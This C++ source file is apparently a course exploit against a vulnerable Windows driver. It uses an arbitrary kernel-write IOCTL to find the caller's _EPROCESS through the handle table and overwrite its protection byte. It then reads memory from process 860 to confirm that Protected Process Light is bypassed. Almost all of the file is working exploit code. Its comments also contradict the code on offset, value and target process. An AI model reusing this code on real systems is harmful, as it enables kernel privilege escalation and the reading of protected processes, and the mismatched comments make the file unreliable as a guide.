/*
 * eprocess_clear.cpp — Part 2 of handcrafted_driver.sys term project
 *
 * Goal: use the arbitrary-kernel-write primitive (IOCTL 0x81000000) to
 *       zero the byte at _EPROCESS+0x4e9 for the process whose
 *       UniqueProcessId == 25572.
 *
 * Build (inside VM, x64 Developer Command Prompt):
 *   cl /std:c++17 /O2 /W4 /EHsc eprocess_clear.cpp /Fe:eprocess_clear.exe
 *
 * Or with g++ (MinGW-w64):
 *   g++ -std=c++17 -O2 -Wall eprocess_clear.cpp -o eprocess_clear.exe \
 *       -lntdll
 */

#define WIN32_LEAN_AND_MEAN
#define NOMINMAX
#include <windows.h>
#include <winternl.h>
#include <iostream> //
#include <cstdint>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <memory>
#include <stdexcept>
#include <string>
#include <vector>
#include <tlhelp32.h>
/* ═══════════════════════════════════════════════════════════════
 *  Driver constants
 * ═══════════════════════════════════════════════════════════════ */

static constexpr const char* DEVICE_PATH = "\\\\.\\ATHpEx";
static constexpr DWORD       IOCTL_ARBRW = 0x81000000;


LPCVOID GetModuleBaseAddress(DWORD processId) {
    LPCVOID baseAddress = nullptr;
    // Take a snapshot of modules inside the target process
    HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPMODULE | TH32CS_SNAPMODULE32, processId);
    
    if (hSnapshot != INVALID_HANDLE_VALUE) {
        MODULEENTRY32 modEntry;
        modEntry.dwSize = sizeof(MODULEENTRY32);
        
        // The first module in the loop is always the main executable image
        if (Module32First(hSnapshot, &modEntry)) {
            baseAddress = reinterpret_cast<LPCVOID>(modEntry.modBaseAddr);
        }
        CloseHandle(hSnapshot);
    }
    return baseAddress;
}
/* IOCTL input structure (METHOD_BUFFERED)
 *   TargetAddress : kernel VA to write to
 *   UserBuffer    : user-mode VA holding the source data
 *   Size          : byte count
 */
#pragma pack(push, 1)
struct IoCtlInput {
    uint64_t TargetAddress;
    uint64_t UserBuffer;
    uint32_t Size;
};
#pragma pack(pop)

/* ═══════════════════════════════════════════════════════════════
 *  Kernel-write helper
 * ═══════════════════════════════════════════════════════════════ */

static bool KernelWrite(HANDLE   hDev,
                        uint64_t kTarget,
                        void*    uSrc,
                        uint32_t size) noexcept
{
    IoCtlInput in{};
    in.TargetAddress = kTarget;
    in.UserBuffer    = reinterpret_cast<uint64_t>(uSrc);
    in.Size          = size;

    DWORD dummy = 0;
    BOOL  ok    = DeviceIoControl(hDev, IOCTL_ARBRW,
                                  &in,  sizeof(in),
                                  nullptr, 0,
                                  &dummy, nullptr);
    if (!ok)
        std::fprintf(stderr, "    [!] DeviceIoControl error: %lu\n",
                     GetLastError());
    return ok != FALSE;
}

/* ═══════════════════════════════════════════════════════════════
 *  NtQuerySystemInformation / handle enumeration
 * ═══════════════════════════════════════════════════════════════ */

 //static constexpr int SystemHandleInformation = 16; // static constexpr int 
static constexpr NTSTATUS STATUS_INFO_LENGTH_MISMATCH = 0xC0000004L;

struct SystemHandleEntry {
    USHORT UniqueProcessId;
    USHORT CreatorBackTraceIndex;
    UCHAR  ObjectTypeIndex;
    UCHAR  HandleAttributes;
    USHORT HandleValue;
    PVOID  Object;          /* kernel object pointer */
    ULONG  GrantedAccess;
};

struct SystemHandleInfo {
    ULONG             NumberOfHandles;
    SystemHandleEntry Handles[1];
};

using PfnNtQSI = NTSTATUS(WINAPI*)(
    SYSTEM_INFORMATION_CLASS, PVOID, ULONG, PULONG);

/* Returns heap-allocated SYSTEM_HANDLE_INFO (caller must free()).
 * Throws std::runtime_error on failure.                          */
static SystemHandleInfo* QueryAllHandles(PfnNtQSI NtQSI)
{
    ULONG bufLen = 1u << 17;   /* start at 128 KiB, double until fits */
    void* buf    = nullptr;
    NTSTATUS st;

    do {
        bufLen <<= 1;
        std::free(buf);
        buf = std::malloc(bufLen);
        if (!buf) throw std::runtime_error("malloc failed");
        st = NtQSI(static_cast<SYSTEM_INFORMATION_CLASS>(SystemHandleInformation),
                   buf, bufLen, nullptr);
    } while (st == STATUS_INFO_LENGTH_MISMATCH);

    if (st != 0) {
        std::free(buf);
        throw std::runtime_error("NtQuerySystemInformation failed: 0x" +
                                 std::to_string(static_cast<unsigned>(st)));
    }
    return static_cast<SystemHandleInfo*>(buf);
}

/* ═══════════════════════════════════════════════════════════════
 *  Locate EPROCESS kernel VA for a given PID
 *
 *  Strategy:
 *    1. OpenProcess(target PID)  →  hVictim
 *    2. Enumerate all handles in the current process's context
 *    3. Match on (UniqueProcessId == myPid, HandleValue == hVictim)
 *    4. .Object is the EPROCESS kernel VA
 * ═══════════════════════════════════════════════════════════════ */

static uint64_t FindEprocessForPid(PfnNtQSI NtQSI, DWORD targetPid)
{
    /* Open the victim process — any access right forces a handle entry */
    HANDLE hVictim = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION,
                                 FALSE, targetPid);
    if (!hVictim)
        throw std::runtime_error("OpenProcess(" +
                                 std::to_string(targetPid) +
                                 ") failed: " +
                                 std::to_string(GetLastError()));

    std::printf("[*] hVictim handle value : 0x%04X\n",
                static_cast<unsigned>(reinterpret_cast<uintptr_t>(hVictim)));

    /* Snapshot handle table */
    std::unique_ptr<SystemHandleInfo, decltype(&std::free)>
        pHI(QueryAllHandles(NtQSI), std::free);

    DWORD  myPid   = GetCurrentProcessId();
    USHORT hValU16 = static_cast<USHORT>(
                         reinterpret_cast<uintptr_t>(hVictim));
    uint64_t eproc = 0;

    for (ULONG i = 0; i < pHI->NumberOfHandles; ++i) {
        const auto& e = pHI->Handles[i];
        if (e.UniqueProcessId == static_cast<USHORT>(myPid) &&
            e.HandleValue     == hValU16)
        {
            eproc = reinterpret_cast<uint64_t>(e.Object);
            break;
        }
    }

    CloseHandle(hVictim);

    if (!eproc)
        throw std::runtime_error("EPROCESS KVA not found in handle table");

    return eproc;
}

/* ═══════════════════════════════════════════════════════════════
 *  Entry point
 * ═══════════════════════════════════════════════════════════════ */

/*
 * EPROCESS_OVERWRITE
 _OFFSET: byte offset inside _EPROCESS to zero.
 *
 * Your assignment specifies 0x4e9.
 *
 * Before the live demo, confirm the field name on the professor's VM:
 *   (WinDbg)  dt nt!_EPROCESS  <EPROCESS addr>
 * and verify the offset is meaningful for what you intend to clear.
 */
static constexpr uint64_t EPROCESS_OVERWRITE_OFFSET = 0x5faULL;
static constexpr DWORD    TARGET_PID            = 25572;

int main()
{
    std::puts("=== EPROCESS byte-clear via handcrafted_driver.sys ===\n");

    /* 1 ── Open the vulnerable device */
    HANDLE hDev = CreateFileA(DEVICE_PATH,
                              GENERIC_READ | GENERIC_WRITE,
                              0, nullptr,
                              OPEN_EXISTING, 0, nullptr);
    if (hDev == INVALID_HANDLE_VALUE) {
        std::fprintf(stderr, "[-] CreateFile(%s) failed: %lu\n",
                     DEVICE_PATH, GetLastError());
        return 1;
    }
    std::printf("[+] Device opened : %p\n", static_cast<void*>(hDev));

    /* 2 ── Resolve NtQuerySystemInformation */
    auto NtQSI = reinterpret_cast<PfnNtQSI>(
                     GetProcAddress(GetModuleHandleA("ntdll.dll"),
                                    "NtQuerySystemInformation"));
    if (!NtQSI) {
        std::puts("[-] NtQuerySystemInformation not found");
        CloseHandle(hDev);
        return 1;
    }

    /* 3 ── Resolve EPROCESS kernel VA for the target process */
    uint64_t eproc = 0;
    try {
        eproc = FindEprocessForPid(NtQSI, GetCurrentProcessId());
    } catch (const std::exception& ex) {
        std::fprintf(stderr, "[-] %s\n", ex.what());
        CloseHandle(hDev);
        return 1;
    }
    std::printf("[+] _EPROCESS (PID %lu) @ kernel VA : 0x%016llX\n",
                static_cast<unsigned long>(TARGET_PID),
                static_cast<unsigned long long>(eproc));

    /* 4 ── Compute the exact kernel address of the target byte */
    uint64_t kTarget = eproc + EPROCESS_OVERWRITE_OFFSET;
    std::printf("[+] Target byte address : 0x%016llX  (_EPROCESS+0x%llX)\n",
                static_cast<unsigned long long>(kTarget),
                static_cast<unsigned long long>(EPROCESS_OVERWRITE_OFFSET));

    /* 5 ── Write a single zero byte there
     *
     *  IoCtlInput.UserBuffer points at `zeroByte` in our process.
     *  The driver's MmProbeAndLockPages pins that page, maps it into
     *  kernel space, and copies Size bytes from it to the physical
     *  frames backing kTarget — bypassing every PTE protection flag.
     */
    uint8_t highestPPByte = 0x72;               // zeroByte = 0x00;
    std::printf("[*] Writing 0x72 to _EPROCESS+0x%llX ...\n",
                static_cast<unsigned long long>(EPROCESS_OVERWRITE_OFFSET));

    if (!KernelWrite(hDev, kTarget, &highestPPByte, sizeof(highestPPByte))) {
        std::puts("[-] KernelWrite failed");
        CloseHandle(hDev);
        return 1;
    }

    std::puts("[+] Byte overwritten successfully.");

    Sleep(500);

    HANDLE hVictim = OpenProcess(PROCESS_QUERY_INFORMATION | PROCESS_VM_READ,
                                 FALSE, (DWORD) 860);
                                 
    if (!hVictim)
        throw std::runtime_error("OpenProcess(" +
                                 std::to_string(860) +
                                 ") failed: " +
                                 std::to_string(GetLastError()));

    std::printf("[*] hVictim handle value : 0x%04X\n",
                static_cast<unsigned>(reinterpret_cast<uintptr_t>(hVictim)));
     //   -------------GEMINI ADDED ---------------------------
     
    SIZE_T bytesRead = 0;
    char buffer[1024];
    // Attempt to read the very beginning of the target process memory space
    if (ReadProcessMemory(hVictim, GetModuleBaseAddress(860), buffer, sizeof(buffer), &bytesRead)) {
    std::printf("[+] Success: Memory is genuinely readable. PPL is inactive/bypassed.\n");
    } else {
    std::printf("[-] Failed to read memory. Error: %lu\n", GetLastError());
    }


    /* 6 ── (Optional) verify by reading back via a second handle lookup
     *       — you would need an arbitrary-read primitive for that,
     *       which this driver does not expose; trust the NTSTATUS == 0. */

    CloseHandle(hDev);
    CloseHandle(hVictim);
        std::cout << "\nExecution finished. Press Enter to close this window..." << std::endl;
    std::cin.get();
    return 0;
}